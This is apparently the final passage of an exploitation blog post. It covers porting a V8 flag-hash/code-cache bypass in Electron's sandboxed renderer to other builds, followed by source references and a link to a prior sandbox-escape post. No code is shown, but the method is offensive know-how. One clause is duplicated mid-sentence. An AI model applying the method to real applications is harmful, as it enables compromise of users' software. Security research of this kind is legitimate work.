The offsets here are for Electron 36.9.5. I also tested the method on Electron 43.x.x (Chromium 150), which embeds a build-time code cache for these bundles, and it worked after recomputing the values. The same process should apply to other builds: download the build and its PDBs, recompute each value as shown, and update the offsets.: download the build and its PDBs, recompute each value as shown, and update the offsets. The two things to check for each version are the bundle’s license banner, whose length sets the space available for the stub, and the V8 behavior the bypass relies on: the lazily computed `flag_hash` and the flag-hash check on cached code.

## References

- V8 13.6, [`src/flags/flags.cc`](https://chromium.googlesource.com/v8/v8/+/refs/heads/13.6-lkgr/src/flags/flags.cc): `v8_flags`, `flag_hash`, `FlagList::Hash()`, `FlagList::FreezeFlags()`.
- V8 13.6, [`src/snapshot/code-serializer.cc`](https://chromium.googlesource.com/v8/v8/+/refs/heads/13.6-lkgr/src/snapshot/code-serializer.cc): `SerializedCodeData`, `SanityCheckWithoutSource()`, `kFlagsMismatch`.
- V8 code review 1011703003, [Serializer: Cache FlagList::Hash result](https://codereview.chromium.org/1011703003): the change that introduced the cached flag hash.
- Electron, [`shell/renderer/electron_sandboxed_renderer_client.cc`](https://ayakael.net/mirrors/electron/src/commit/2da16d779e2a01d0361c466986e298f46ab60ac1/shell/renderer/electron_sandboxed_renderer_client.cc): wrapping `sandbox_bundle` in a function that takes the `binding` object (mirror; confirm against the `v36.9.5` tag).
- V8 13.6, [`test/mjsunit/wasm/wasm-module-builder.js`](https://chromium.googlesource.com/v8/v8/+/refs/heads/13.6-lkgr/test/mjsunit/wasm/wasm-module-builder.js): the WebAssembly module builder used by the demo.
- [*From V8 Sandbox Escape to Renderer Code Execution*](https://p3rr0x.github.io/browser-exploitation/v8/2026/12/21/v8-sandbox-escape-to-renderer-code-execution.html): my previous post, covering how to get native code execution in the renderer.

<style>
.post-content table { display: block; overflow-x: auto; }
.post-content p, .post-content li { overflow-wrap: anywhere; }
</style>
